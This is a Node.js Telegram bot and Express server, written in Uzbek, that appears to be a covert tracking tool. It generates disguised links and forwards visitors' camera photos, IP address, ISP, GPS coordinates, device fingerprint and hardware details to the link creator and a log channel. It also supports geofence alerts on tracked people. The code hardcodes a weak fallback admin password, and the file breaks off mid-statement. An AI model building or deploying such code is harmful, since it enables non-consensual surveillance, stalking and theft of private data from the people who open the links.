require('dotenv').config();
const express = require('express');
const multer = require('multer');
const { Telegraf, Markup } = require('telegraf');
const axios = require('axios');
const FormData = require('form-data');
const path = require('path');
const fs = require('fs');
const { v4: uuidv4 } = require('uuid');

// ==========================================
// 1. MUHIT VA SOZLAMALAR
// ==========================================
if (!process.env.BOT_TOKEN) {
  console.error("❌ XATO: BOT_TOKEN kiritilmagan!");
  process.exit(1);
}

const publicDir = path.join(__dirname, 'public');
const uploadDir = path.join(__dirname, 'uploads');
const dbFile = path.join(__dirname, 'data.json');

[publicDir, uploadDir].forEach(dir => {
  if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
});

const SUPER_ADMIN_ID = String(process.env.SUPER_ADMIN_ID || '').trim();
const ADMIN_IDS = String(process.env.ADMIN_CHAT_ID || SUPER_ADMIN_ID)
  .split(',')
  .map(id => id.trim())
  .filter(Boolean);
const ADMIN_PASS = process.env.ADMIN_PASS || 'admin123';
const PORT = Number(process.env.PORT) || 3000;

// Render avtomatik RENDER_EXTERNAL_URL beradi
const CURRENT_HOST_URL = (
  process.env.HOST_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  `http://localhost:${PORT}`
).replace(/\/$/, '');

const app = express();
app.set('trust proxy', true);
const bot = new Telegraf(process.env.BOT_TOKEN);

// ==========================================
// 2. BAZA VA MIGRATSIYA
// ==========================================
let db = { users: {}, links: {}, geofences: {}, reports: [], settings: { logChannel: '' } };
const FALLBACK_OWNER = SUPER_ADMIN_ID || ADMIN_IDS[0] || '';

if (fs.existsSync(dbFile)) {
  try {
    const parsed = JSON.parse(fs.readFileSync(dbFile, 'utf8'));
    db.users = parsed.users || {};
    db.links = parsed.links || {};
    db.geofences = parsed.geofences || {};
    db.reports = Array.isArray(parsed.reports) ? parsed.reports : [];
    db.settings = parsed.settings || { logChannel: '' };
    delete db.users['👥 Foydalanuvchilar'];

    for (const [id, u] of Object.entries(db.users)) {
      if (!u.id) u.id = id;
    }
    for (const [id, l] of Object.entries(db.links)) {
      if (!l.id) l.id = id;
      if (!l.ownerId) l.ownerId = FALLBACK_OWNER;
      if (l.active === undefined) l.active = true;
      if (l.usedCount === undefined) l.usedCount = 0;
      if (l.maxUses === undefined) l.maxUses = null;
      if (!l.openedBy) l.openedBy = {};
    }
    for (const ownerId of Object.keys(db.geofences)) {
      const arr = db.geofences[ownerId];
      if (Array.isArray(arr)) arr.forEach(z => { if (!z.id) z.id = uuidv4().substring(0, 6); });
    }
    for (const r of db.reports) {
      if (!r.id) r.id = uuidv4().substring(0, 8);
    }
  } catch (e) {
    console.error("⚠️ Bazani o'qishda xato:", e.message);
  }
}

let isSaving = false;
let saveQueued = false;

function saveDb() {
  if (isSaving) { saveQueued = true; return; }
  isSaving = true;
  if (db.reports.length > 1000) db.reports = db.reports.slice(-1000);
  const tempFile = `${dbFile}.tmp`;
  fs.writeFile(tempFile, JSON.stringify(db, null, 2), (err) => {
    if (!err) {
      fs.rename(tempFile, dbFile, () => {
        isSaving = false;
        if (saveQueued) { saveQueued = false; saveDb(); }
      });
    } else {
      isSaving = false;
    }
  });
}

// ==========================================
// 3. YORDAMCHI FUNKSIYALAR
// ==========================================
const adminState = {};
const userStates = {};
const rateLimitMap = new Map();

function isRateLimited(key, ms) {
  const now = Date.now();
  const last = rateLimitMap.get(key) || 0;
  if (now - last < ms) return true;
  rateLimitMap.set(key, now);
  if (rateLimitMap.size > 15000) rateLimitMap.clear();
  return false;
}

function esc(str) {
  return String(str || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function isSuperAdmin(userId) {
  return String(userId) === SUPER_ADMIN_ID;
}

function isAdmin(userId) {
  return ADMIN_IDS.includes(String(userId)) || isSuperAdmin(userId);
}

function canUse(userId) {
  return isAdmin(userId) || db.users[userId]?.status === 'active';
}

async function getIpDetails(req) {
  const rawIp = req.headers['cf-connecting-ip'] || req.headers['x-forwarded-for']?.split(',')[0] || req.ip || '';
  const cleanIp = rawIp.replace('::ffff:', '').trim();
  if (!cleanIp || cleanIp === '127.0.0.1' || cleanIp === '::1') {
    return { ip: cleanIp || 'Lokal', location: 'Lokal tarmoq', isp: 'Lokal' };
  }
  try {
    const res = await axios.get(`http://ip-api.com/json/${cleanIp}?fields=status,country,city,isp,query`, { timeout: 3000 });
    if (res.data?.status === 'success') {
      return {
        ip: res.data.query,
        location: `${res.data.country}, ${res.data.city}`,
        isp: res.data.isp
      };
    }
  } catch (e) {}
  return { ip: cleanIp, location: 'Noma\'lum', isp: 'Noma\'lum' };
}

function getDistanceMeters(lat1, lon1, lat2, lon2) {
  const R = 6371e3;
  const φ1 = (lat1 * Math.PI) / 180;
  const φ2 = (lat2 * Math.PI) / 180;
  const Δφ = ((lat2 - lat1) * Math.PI) / 180;
  const Δλ = ((lon2 - lon1) * Math.PI) / 180;
  const a = Math.sin(Δφ / 2) ** 2 + Math.cos(φ1) * Math.cos(φ2) * Math.sin(Δλ / 2) ** 2;
  return R * 2 * Math.atan2(Math.sqrt(a), Math.sqrt(1 - a));
}

async function sendToLogChannel(text, parseMode = 'HTML') {
  const logChannel = db.settings?.logChannel;
  if (!logChannel) return;
  await bot.telegram.sendMessage(logChannel, text, { parse_mode: parseMode }).catch(err => {
    console.error('Log kanalga yuborishda xato:', err.message);
  });
}

async function checkGeofences(ownerId, lat, lon) {
  const zones = db.geofences[ownerId];
  if (!zones || !Array.isArray(zones)) return;
  let changed = false;
  for (const zone of zones) {
    const dist = getDistanceMeters(lat, lon, zone.lat, zone.lon);
    const isNowInside = dist <= (zone.radius || 200);
    if (isNowInside && !zone.inside) {
      zone.inside = true;
      changed = true;
      await bot.telegram.sendMessage(
        ownerId,
        `🚨 <b>GEOFENCE OGOHLANTIRISH!</b>\n\n📍 Hudud: <b>${esc(zone.name)}</b>\n✅ Holat: Hududga <b>KIRDI</b> (Masofa: ${Math.round(dist)} m)`,
        { parse_mode: 'HTML' }
      ).catch(() => {});
      await sendToLogChannel(`🚨 <b>Geofence:</b> <code>${ownerId}</code> "${esc(zone.name)}" hududiga KIRDI`);
    } else if (!isNowInside && zone.inside) {
      zone.inside = false;
      changed = true;
      await bot.telegram.sendMessage(
        ownerId,
        `⚠️ <b>GEOFENCE OGOHLANTIRISH!</b>\n\n📍 Hudud: <b>${esc(zone.name)}</b>\n🚪 Holat: Hududdan <b>CHIQDI</b> (Masofa: ${Math.round(dist)} m)`,
        { parse_mode: 'HTML' }
      ).catch(() => {});
      await sendToLogChannel(`⚠️ <b>Geofence:</b> <code>${ownerId}</code> "${esc(zone.name)}" hududidan CHIQDI`);
    }
  }
  if (changed) saveDb();
}

// ==========================================
// 4. PASTKI DOIMIY MENYU
// ==========================================
const MENU = {
  INSTA: '📸 Standart Havola',
  IMAGE: '🖼 Rasm + Havola',
  TEXT: '📝 Matn + Havola',
  MY_LINKS: '🔗 Mening havolalarim',
  REPORTS: '📋 Oxirgi hisobotlar',
  USERS: '👥 Foydalanuvchilar',
  STATS: '📊 Statistika',
  ADD_USER: '➕ User qo\'shish',
  DEL_USER: '🗑 User o\'chirish',
  FIND_USER: '🔍 User qidirish',
  GEOS: '📍 Geofencelar',
  ADD_GEO: '📍 Geofence qo\'shish',
  LOG_CH: '📢 Log kanal',
  WEB_APP: '🌐 Web Ilova'
};

const ALL_MENU_TEXTS = new Set(Object.values(MENU));

function getMainMenuKeyboard(userId) {
  const rows = [
    [MENU.INSTA, MENU.IMAGE],
    [MENU.TEXT, MENU.MY_LINKS],
    [MENU.REPORTS]
  ];

  if (isAdmin(userId)) {
    rows.push([MENU.USERS, MENU.STATS]);
  }

  if (isSuperAdmin(userId)) {
    rows.push([MENU.ADD_USER, MENU.DEL_USER]);
    rows.push([MENU.FIND_USER, MENU.GEOS]);
    rows.push([MENU.ADD_GEO, MENU.LOG_CH]);
    rows.push([MENU.WEB_APP]);
  } else {
    rows.push([MENU.WEB_APP]);
  }

  return Markup.keyboard(rows).resize();
}

function getLimitInlineKeyboard() {
  return Markup.inlineKeyboard([
    [
      Markup.button.callback('1 marta', 'lim_1'),
      Markup.button.callback('2 marta', 'lim_2'),
      Markup.button.callback('5 marta', 'lim_5')
    ],
    [
      Markup.button.callback('10 marta', 'lim_10'),
      Markup.button.callback('♾ Cheksiz', 'lim_inf'),
      Markup.button.callback('✏️ Qo\'lda', 'lim_custom')
    ],
    [Markup.button.callback('❌ Bekor qilish', 'lim_cancel')]
  ]);
}

function createLink(ownerId, type, maxUses, extra = {}) {
  const linkId = uuidv4().substring(0, 8);
  db.links[linkId] = {
    id: linkId,
    type,
    ownerId,
    maxUses: (maxUses === 0 || maxUses === null) ? null : maxUses,
    usedCount: 0,
    clicks: 0,
    active: true,
    openedBy: {},
    createdAt: new Date().toLocaleString('uz-UZ'),
    ...extra
  };
  saveDb();
  return linkId;
}

function formatLimit(maxUses) {
  return (maxUses === null || maxUses === undefined) ? '♾ Cheksiz' : `${maxUses} marta`;
}

// ==========================================
// 5. RASM VA VIDEO YUBORISH
// ==========================================
async function sendReportToTelegram(photoPath, time, ownerId, deviceInfo, screenTime, linkId, cameraType, ipDetails, lat, lon) {
  const token = process.env.BOT_TOKEN;
  const url = `https://api.telegram.org/bot${token}/sendPhoto`;

  const linkTag = linkId ? `#link_${esc(linkId)}` : '';
  const camTitle = esc(cameraType || '📸 Kamera');
  let caption = `<b>${camTitle}</b> ${linkTag}\n🕒 <b>Vaqt:</b> ${esc(time || 'N/A')}`;
  const add = (s) => { if (caption.length + s.length < 1000) caption += s; };

  if (deviceInfo?.tgUser) add(`\n👤 <b>Telegram:</b> ${esc(deviceInfo.tgUser)}`);
  if (ownerId) add(`\n👤 <b>Egasi ID:</b> <code>${esc(ownerId)}</code>`);

  if (ipDetails) {
    add(`\n\n🌐 <b>Tarmoq va IP:</b>`);
    add(`\n• IP: <code>${esc(ipDetails.ip)}</code>`);
    add(`\n• Manzil: <code>${esc(ipDetails.location)}</code>`);
    add(`\n• Provayder: <code>${esc(ipDetails.isp)}</code>`);
  }

  if (deviceInfo) {
    add(`\n\n📱 <b>Qurilma:</b>`);
    add(`\n• ID: <code>${esc(deviceInfo.fingerprint || 'N/A')}</code>`);
    add(`\n• Model / OS: <code>${esc(deviceInfo.model || 'N/A')}</code>`);
    add(`\n• Brauzer / Ekran: <code>${esc(deviceInfo.browser || 'N/A')} | ${esc(deviceInfo.screen || 'N/A')}</code>`);
    add(`\n• CPU / RAM: <code>${esc(deviceInfo.cpu || 'N/A')} | ${esc(deviceInfo.ram || 'N/A')}</code>`);
    if (deviceInfo.gpu && deviceInfo.gpu !== "Noma'lum") add(`\n• GPU: <code>${esc(deviceInfo.gpu)}</code>`);
    if (deviceInfo.motion && deviceInfo.motion !== "Noma'lum") add(`\n• Holat: <code>${esc(deviceInfo.motion)}</code>`);
    if (deviceInfo.battery && deviceInfo.battery !== "Noma'lum") add(`\n• Quvvat: <code>${esc(deviceInfo.battery)}</code>`);
    if (deviceInfo.network && deviceInfo.network !== "Noma'lum") add(`\n• Tarmoq: <code>${esc(deviceInfo.network)}</code>`);
    if (deviceInfo.timezone) add(`\n• Vaqt mintaqasi: <code>${esc(deviceInfo.timezone)}</code>`);
  }

  if (screenTime) add(`\n\n⏱ <b>Sahifada:</b> ${esc(screenTime)}`);
  if (lat && lon) add(`\n📍 <a href="https://maps.google.com/?q=${lat},${lon}">Xaritada ochish</a>`);

  const recipientsSet = new Set();
  if (ownerId === SUPER_ADMIN_ID) ADMIN_IDS.forEach(id => recipientsSet.add(id));
  else if (ownerId) recipientsSet.add(ownerId);
  if (db.settings?.logChannel) recipientsSet.add(db.settings.logChannel);

  const requests = Array.from(recipientsSet).map(chatId => {
    const formData = new FormData();
    formData.append('chat_id', chatId);
    formData.append('photo', fs.createReadStream(photoPath));
    formData.append('caption', caption);
    formData.append('parse_mode', 'HTML');
    return axios.post(url, formData, { headers: formData.getHeaders(), timeout: 15000 }).catch(err => {
      console.error(`Telegramga yuborishda xato (${chatId}):`, err.response?.data?.description || err.message);
    });
  });

  await Promise.all(requests);
}

// ==========================================
// 6. BOT KOMANDALARI
// ==========================================
bot.start((ctx) => {
  const userId = String(ctx.from.id);
  delete adminState[userId];
  delete userStates[userId];

  if (isAdmin(userId)) {
    adminState[userId] = { step: 'awaiting_password' };
    return ctx.reply('🔐 <b>Admin panel</b>\nDavom etish uchun parolni kiriting:', { parse_mode: 'HTML' });
  }

  if (!db.users[userId]) {
    db.users[userId] = {
      id: userId,
      name: ctx.from.first_name || "Noma'lum",
      username: ctx.from.username ? `@${ctx.from.username}` : '',
      status: 'pending',
      joinedAt: new Date().toISOString()
    };
    saveDb();
  }

  const user = db.users[userId];
  if (user.status === 'pending') {
    ctx.reply('⏳ <b>So\'rovingiz adminga yuborildi.</b>\nTasdiqlanishini kuting...', { parse_mode: 'HTML' });
    ADMIN_IDS.forEach(adminId => {
      bot.telegram.sendMessage(
        adminId,
        `🆕 <b>Yangi foydalanuvchi so'rovi!</b>\n\n👤 Ism: ${esc(user.name)} ${esc(user.username)}\n🆔 ID: <code>${userId}</code>`,
        {
          parse_mode: 'HTML',
          ...Markup.inlineKeyboard([[
            Markup.button.callback('✅ Tasdiqlash', `accept_${userId}`),
            Markup.button.callback('❌ Rad etish', `reject_${userId}`)
          ]])
        }
      ).catch(() => {});
    });
  } else if (user.status === 'active') {
    ctx.reply(`👋 Xush kelibsiz, <b>${esc(user.name)}</b>!\nPastdagi menyudan foydalaning:`, {
      parse_mode: 'HTML',
      ...getMainMenuKeyboard(userId)
    });
  } else {
    ctx.reply('🚫 Sizning kirishingiz cheklangan.');
  }
});

bot.command('cancel', (ctx) => {
  const userId = String(ctx.from.id);
  delete adminState[userId];
  delete userStates[userId];
  ctx.reply('❌ Bekor qilindi. Pastdagi menyudan tanlang:', getMainMenuKeyboard(userId));
});

// ==========================================
// 7. INLINE CALLBACKLAR
// ==========================================
bot.action(/^accept_(.+)/, (ctx) => {
  ctx.answerCbQuery();
  if (!isAdmin(ctx.from.id)) return;
  const targetId = ctx.match[1];
  if (db.users[targetId]) {
    db.users[targetId].status = 'active';
    saveDb();
    ctx.editMessageText(`✅ Foydalanuvchi (<code>${targetId}</code>) tasdiqlandi!`, { parse_mode: 'HTML' }).catch(()=>{});
    bot.telegram.sendMessage(targetId, '🎉 <b>Tabriklaymiz!</b> Kirish huquqingiz tasdiqlandi.', {
      parse_mode: 'HTML',
      ...getMainMenuKeyboard(targetId)
    }).catch(() => {});
  }
});

bot.action(/^reject_(.+)/, (ctx) => {
  ctx.answerCbQuery();
  if (!isAdmin(ctx.from.id)) return;
  const targetId = ctx.match[1];
  if (db.users[targetId]) {
    db.users[targetId].status = 'banned';
    saveDb();
    ctx.editMessageText(`❌ Foydalanuvchi (<code>${targetId}</code>) rad etildi.`, { parse_mode: 'HTML' }).catch(()=>{});
  }
});

bot.action(/^lim_(.+)$/, async (ctx) => {
  ctx.answerCbQuery();
  const userId = String(ctx.from.id);
  const state = userStates[userId];
  if (!state || state.step !== 'awaiting_limit') return;

  const val = ctx.match[1];
  if (val === 'cancel') {
    delete userStates[userId];
    return ctx.editMessageText('❌ Bekor qilindi.').catch(()=>{});
  }
  if (val === 'custom') {
    userStates[userId] = { ...state, step: 'awaiting_custom_limit' };
    return ctx.editMessageText('✏️ Havola necha marta ochilishi mumkin? Faqat raqam kiriting:').catch(()=>{});
  }

  const maxUses = val === 'inf' ? null : parseInt(val, 10);
  await ctx.editMessageText(`✅ Limit: <b>${formatLimit(maxUses)}</b>`, { parse_mode: 'HTML' }).catch(()=>{});
  await proceedAfterLimit(ctx, userId, state.linkType, maxUses);
});

async function proceedAfterLimit(ctx, userId, linkType, maxUses) {
  if (linkType === 'insta') {
    const linkId = createLink(userId, 'insta', maxUses);
    return ctx.reply(
      `✅ <b>Standart havola tayyor!</b>\n\n🔗 <b>Havola:</b>\n<code>${CURRENT_HOST_URL}/v/${linkId}</code>\n🎯 Limit: <b>${formatLimit(maxUses)}</b>`,
      { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) }
    );
  }
  if (linkType === 'image') {
    userStates[userId] = { step: 'awaiting_image', maxUses };
    return ctx.reply('🖼 Havola ichida ko\'rinadigan <b>rasmni yuboring</b>:', { parse_mode: 'HTML' });
  }
  if (linkType === 'text') {
    userStates[userId] = { step: 'awaiting_text', maxUses };
    return ctx.reply('📝 Havola ochilganda chiqadigan <b>matnni yozing</b>:', { parse_mode: 'HTML' });
  }
}

bot.action(/^linkinfo_(.+)/, (ctx) => {
  ctx.answerCbQuery();
  const linkId = ctx.match[1];
  const l = db.links[linkId];
  if (!l) return ctx.reply('Havola topilmadi.');
  const userId = String(ctx.from.id);
  if (l.ownerId !== userId && !isSuperAdmin(userId)) return;

  const reps = db.reports.filter(r => r.linkId === linkId);
  const uniqueFp = new Set(reps.map(r => r.device?.fingerprint).filter(Boolean));
  const uniqueIp = new Set(reps.map(r => r.ip).filter(Boolean));

  let msg =
    `<b>🔗 Havola tahlili</b>\n\n` +
    `🆔 ID: <code>${linkId}</code>\n` +
    `📂 Turi: <b>${l.type}</b>\n` +
    `📌 Holat: ${l.active === false ? '⏸ To\'xtatilgan' : '🟢 Faol'}\n` +
    `🎯 Limit: <b>${formatLimit(l.maxUses)}</b>\n` +
    `🚪 Ishlatilgan: <b>${l.usedCount || 0}</b>\n` +
    `👆 Kirishlar: <b>${l.clicks || 0}</b>\n` +
    `📋 Qaydlar: <b>${reps.length}</b>\n` +
    `📱 Unikal qurilmalar: <b>${uniqueFp.size}</b>\n` +
    `🌐 Unikal IP: <b>${uniqueIp.size}</b>`;

  const buttons = [
    [Markup.button.callback(l.active === false ? '▶️ Yoqish' : '⏸ To\'xtatish', `linktoggle_${linkId}`)],
    [Markup.button.callback('🗑 O\'chirish', `dellink_${linkId}`)]
  ];
  ctx.reply(msg, { parse_mode: 'HTML', ...Markup.inlineKeyboard(buttons) });
});

bot.action(/^linktoggle_(.+)/, (ctx) => {
  ctx.answerCbQuery();
  const linkId = ctx.match[1];
  const l = db.links[linkId];
  if (!l) return;
  const userId = String(ctx.from.id);
  if (l.ownerId !== userId && !isAdmin(userId)) return;
  l.active = (l.active === false) ? true : false;
  saveDb();
  ctx.reply(l.active ? `✅ <code>${linkId}</code> yoqildi.` : `⏸ <code>${linkId}</code> to'xtatildi.`, { parse_mode: 'HTML' });
});

bot.action(/^dellink_(.+)/, (ctx) => {
  ctx.answerCbQuery('O\'chirildi');
  const linkId = ctx.match[1];
  const userId = String(ctx.from.id);
  if (db.links[linkId] && (db.links[linkId].ownerId === userId || isSuperAdmin(userId))) {
    if (db.links[linkId].imageUrl) {
      const imgPath = path.join(publicDir, db.links[linkId].imageUrl);
      if (fs.existsSync(imgPath)) fs.unlinkSync(imgPath);
    }
    delete db.links[linkId];
    saveDb();
    ctx.editMessageText(`🗑 Havola (<code>${linkId}</code>) o'chirildi.`, { parse_mode: 'HTML' }).catch(()=>{});
  }
});

bot.action(/^uinfo_(.+)/, (ctx) => {
  ctx.answerCbQuery();
  if (!isSuperAdmin(ctx.from.id)) return;
  const targetId = ctx.match[1];
  const u = db.users[targetId];
  if (!u) return ctx.reply('Foydalanuvchi topilmadi.');
  const uLinks = Object.values(db.links).filter(l => l.ownerId === targetId).length;
  const uReports = db.reports.filter(r => r.userId === targetId).length;
  const msg =
    `👤 <b>Foydalanuvchi:</b>\n🆔 <code>${targetId}</code>\n👤 ${esc(u.name || 'N/A')}\n📛 ${esc(u.username || '—')}\n📌 ${u.status}\n🔗 ${uLinks} | 📋 ${uReports}`;
  const btns = [];
  if (u.status === 'pending') btns.push([Markup.button.callback('✅ Tasdiqlash', `accept_${targetId}`), Markup.button.callback('❌ Rad etish', `reject_${targetId}`)]);
  if (u.status === 'active') btns.push([Markup.button.callback('🚫 Bloklash', `userban_${targetId}`)]);
  if (u.status === 'banned') btns.push([Markup.button.callback('✅ Blokdan chiqarish', `userunban_${targetId}`)]);
  btns.push([Markup.button.callback('🗑 O\'chirish', `userdel_${targetId}`)]);
  ctx.reply(msg, { parse_mode: 'HTML', ...Markup.inlineKeyboard(btns) });
});

bot.action(/^userban_(.+)/, (ctx) => {
  ctx.answerCbQuery('Bloklandi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const targetId = ctx.match[1];
  if (db.users[targetId]) { db.users[targetId].status = 'banned'; saveDb(); ctx.editMessageText(`🚫 <code>${targetId}</code> bloklandi.`, { parse_mode: 'HTML' }).catch(()=>{}); }
});

bot.action(/^userunban_(.+)/, (ctx) => {
  ctx.answerCbQuery('Faollashtirildi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const targetId = ctx.match[1];
  if (db.users[targetId]) { db.users[targetId].status = 'active'; saveDb(); ctx.editMessageText(`✅ <code>${targetId}</code> faollashtirildi.`, { parse_mode: 'HTML' }).catch(()=>{}); }
});

bot.action(/^userdel_(.+)/, (ctx) => {
  ctx.answerCbQuery('O\'chirildi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const targetId = ctx.match[1];
  if (db.users[targetId]) { delete db.users[targetId]; saveDb(); ctx.editMessageText(`🗑 <code>${targetId}</code> o'chirildi.`, { parse_mode: 'HTML' }).catch(()=>{}); }
});

bot.action(/^geodel_(\d+)_([a-z0-9]+)$/i, (ctx) => {
  ctx.answerCbQuery('O\'chirildi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const [, ownerId, geoId] = ctx.match;
  if (db.geofences[ownerId]) {
    db.geofences[ownerId] = db.geofences[ownerId].filter(z => (z.id || 'x') !== geoId);
    saveDb();
    ctx.editMessageText('🗑 Geofence o\'chirildi.', { parse_mode: 'HTML' }).catch(()=>{});
  }
});

bot.action('admin_clear_reports', (ctx) => {
  ctx.answerCbQuery('Tozalandi');
  if (!isSuperAdmin(ctx.from.id)) return;
  db.reports = [];
  saveDb();
  ctx.reply('🧹 Barcha hisobotlar tozalandi.');
});

// ==========================================
// 8. MATN VA RASM QABUL QILISH
// ==========================================
bot.on('text', async (ctx) => {
  const userId = String(ctx.from.id);
  const text = ctx.message.text.trim();

  if (isAdmin(userId)) {
    const aState = adminState[userId];
    if (aState?.step === 'awaiting_password') {
      if (text === ADMIN_PASS) {
        adminState[userId] = { step: 'idle' };
        return ctx.reply('✅ <b>Xush kelibsiz, Admin!</b> Boshqaruv paneli:', {
          parse_mode: 'HTML',
          ...getMainMenuKeyboard(userId)
        });
      }
      return ctx.reply('❌ Parol noto\'g\'ri!');
    }
  }

  if (isAdmin(userId)) {
    const aState = adminState[userId] || userStates[userId];

    if (aState?.step === 'awaiting_new_user_id') {
      if (!/^\d+$/.test(text)) return ctx.reply('⚠️ ID raqamlardan iborat bo\'lishi kerak!');
      db.users[text] = { id: text, name: "Admin qo'shgan", status: 'active', joinedAt: new Date().toISOString() };
      saveDb();
      adminState[userId] = { step: 'idle' };
      return ctx.reply(`✅ <code>${text}</code> qo'shildi!`, { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) });
    }

    if (aState?.step === 'awaiting_delete_id') {
      if (db.users[text]) {
        delete db.users[text];
        saveDb();
        ctx.reply(`🗑 <code>${text}</code> o'chirildi!`, { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) });
      } else ctx.reply('⚠️ Bunday ID topilmadi.');
      adminState[userId] = { step: 'idle' };
      return;
    }

    if (aState?.step === 'awaiting_find_user') {
      adminState[userId] = { step: 'idle' };
      const u = db.users[text];
      if (!u) return ctx.reply('⚠️ Topilmadi.');
      return ctx.reply(`👤 <b>${esc(u.name)}</b> (<code>${text}</code>) — ${u.status}`, { parse_mode: 'HTML' });
    }

    if (aState?.step === 'awaiting_geo_user') {
      adminState[userId] = { step: 'awaiting_geo_name', targetId: text };
      return ctx.reply('🏷 Hudud nomini kiriting:');
    }
    if (aState?.step === 'awaiting_geo_name') {
      adminState[userId] = { ...aState, step: 'awaiting_geo_coords', geoName: text };
      return ctx.reply('🌐 Koordinatalarni <code>lat, lon</code> ko\'rinishida yuboring:', { parse_mode: 'HTML' });
    }
    if (aState?.step === 'awaiting_geo_coords') {
      const parts = text.split(',').map(p => parseFloat(p.trim()));
      if (parts.length === 2 && !isNaN(parts[0]) && !isNaN(parts[1])) {
        if (!db.geofences[aState.targetId]) db.geofences[aState.targetId] = [];
        db.geofences[aState.targetId].push({
          id: uuidv4().substring(0, 6),
          name: aState.geoName,
          lat: parts[0],
          lon: parts[1],
          radius: 200,
          inside: false
        });
        saveDb();
        adminState[userId] = { step: 'idle' };
        return ctx.reply(`✅ Geofence "${esc(aState.geoName)}" o'rnatildi!`, { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) });
      }
      return ctx.reply('❌ Format: <code>40.7238, 72.7564</code>', { parse_mode: 'HTML' });
    }

    if (aState?.step === 'awaiting_log_channel') {
      let channel = text.trim();
      adminState[userId] = { step: 'idle' };
      if (!channel.startsWith('@') && !channel.startsWith('-100')) {
        return ctx.reply('⚠️ Kanal <code>-100...</code> yoki <code>@kanal</code> bo\'lsin!', { parse_mode: 'HTML' });
      }
      try {
        await bot.telegram.sendMessage(channel, `✅ <b>Log kanali ulandi!</b>`, { parse_mode: 'HTML' });
        db.settings.logChannel = channel;
        saveDb();
        return ctx.reply(`✅ Log kanal: <code>${esc(channel)}</code>`, { parse_mode: 'HTML', ...getMainMenuKeyboard(userId) });
      } catch (err) {
        return ctx.reply(`❌ Xato: <code>${esc(err.message)}</code>\nBotni kanalga admin qiling!`, { parse_mode: 'HTML' });
      }
    }
  }

  if (ALL_MENU_TEXTS.has(text)) {
    delete adminState[userId];
    delete userStates[userId];

    if (!canUse(userId)) return ctx.reply('🚫 Ruxsat yo\'q yoki obuna tasdiqlanmagan.');

    switch (text) {
      case MENU.INSTA:
        userStates[userId] = { step: 'awaiting_limit', linkType: 'insta' };
        return ctx.reply('🎯 <b>Standart havola</b> limitini tanlang:', { parse_mode: 'HTML', ...getLimitInlineKeyboard() });
      case MENU.IMAGE:
        userStates[userId] = { step: 'awaiting_limit', linkType: 'image' };
        return ctx.reply('🎯 <b>Rasmli havola</b> limitini tanlang:', { parse_mode: 'HTML', ...getLimitInlineKeyboard() });
      case MENU.TEXT:
        userStates[userId] = { step: 'awaiting_limit', linkType: 'text' };
        return ctx.reply('🎯 <b>Matnli havola</b> limitini tanlang:', { parse_mode: 'HTML', ...getLimitInlineKeyboard() });

      case MENU.MY_LINKS: {
        const myLinks = Object.values(db.links).filter(l => l.ownerId === userId);
        if (!myLinks.length) return ctx.reply('📭 Havolalar yo\'q.');
        let msg = '🔗 <b>Havolalaringiz:</b>\n\n';
        const inline = [];
        myLinks.slice(-10).forEach((l, i) => {
          const typeLabel = l.type === 'insta' ? '📸' : l.type === 'image' ? '🖼' : '📝';
          msg += `${i + 1}. ${typeLabel} | <b>${l.usedCount || 0}/${l.maxUses ?? '∞'}</b>\n<code>${CURRENT_HOST_URL}/v/${l.id}</code>\n\n`;
          inline.push([
            Markup.button.callback(`📊 Tahlil (${l.id})`, `linkinfo_${l.id}`),
            Markup.button.callback('🗑', `dellink_${l.id}`)
          ]);
        });
        return ctx.reply(msg, { parse_mode: 'HTML', ...Markup.inlineKeyboard(inline) });
      }

      case MENU.REPORTS: {
        let reps = db.reports;
        if (!isSuperAdmin(userId)) reps = reps.filter(r => r.userId === userId);
        reps = reps.slice(-8).reverse();
        if (!reps.length) return ctx.reply('📭 Hisobotlar yo\'q.');
        let msg = `📋 <b>Oxirgi hisobotlar:</b>\n\n`;
        reps.forEach((r, i) => {
          msg += `<b>${i + 1}.</b> 🕒 ${esc(r.time || 'N/A')}\n`;
          if (r.linkId) msg += `🔗 <code>${esc(r.linkId)}</code>\n`;
          if (r.ip) msg += `🌐 <code>${esc(r.ip)}</code>\n`;
          if (r.lat && r.lon) msg += `📍 <a href="https://maps.google.com/?q=${r.lat},${r.lon}">Xarita</a>\n`;
          msg += `────────────\n`;
        });
        return ctx.reply(msg, { parse_mode: 'HTML', disable_web_page_preview: true });
      }

      case MENU.USERS: {
        if (!isAdmin(userId)) return;
        const users = Object.values(db.users);
        if (!users.length) return ctx.reply('Foydalanuvchilar yo\'q.');
        let list = `👥 <b>Foydalanuvchilar (${users.length}):</b>\n\n`;
        const btns = [];
        users.forEach((u, i) => {
          const icon = u.status === 'active' ? '✅' : u.status === 'pending' ? '⏳' : '🚫';
          list += `${i + 1}. ${icon} <b>${esc(u.name)}</b> (<code>${u.id}</code>)\n`;
          if (isSuperAdmin(userId)) btns.push([Markup.button.callback(`${icon} ${u.name} (${u.id})`, `uinfo_${u.id}`)]);
        });
        return ctx.reply(list, { parse_mode: 'HTML', ...(btns.length ? Markup.inlineKeyboard(btns) : {}) });
      }

      case MENU.STATS: {
        if (!isAdmin(userId)) return;
        return ctx.reply(
          `📊 <b>Statistika:</b>\n\n🌐 <code>${CURRENT_HOST_URL}</code>\n📢 Log: <code>${esc(db.settings?.logChannel || 'Yo\'q')}</code>\n👥 Users: <b>${Object.keys(db.users).length}</b>\n🔗 Links: <b>${Object.keys(db.links).length}</b>\n📸 Reports: <b>${db.reports.length}</b>`,
          { parse_mode: 'HTML' }
        );
      }

      case MENU.ADD_USER:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_new_user_id' };
        return ctx.reply('➕ Yangi foydalanuvchi <b>ID</b> sini kiriting:', { parse_mode: 'HTML' });

      case MENU.DEL_USER:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_delete_id' };
        return ctx.reply('🗑 O\'chiriladigan <b>ID</b> sini kiriting:', { parse_mode: 'HTML' });

      case MENU.FIND_USER:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_find_user' };
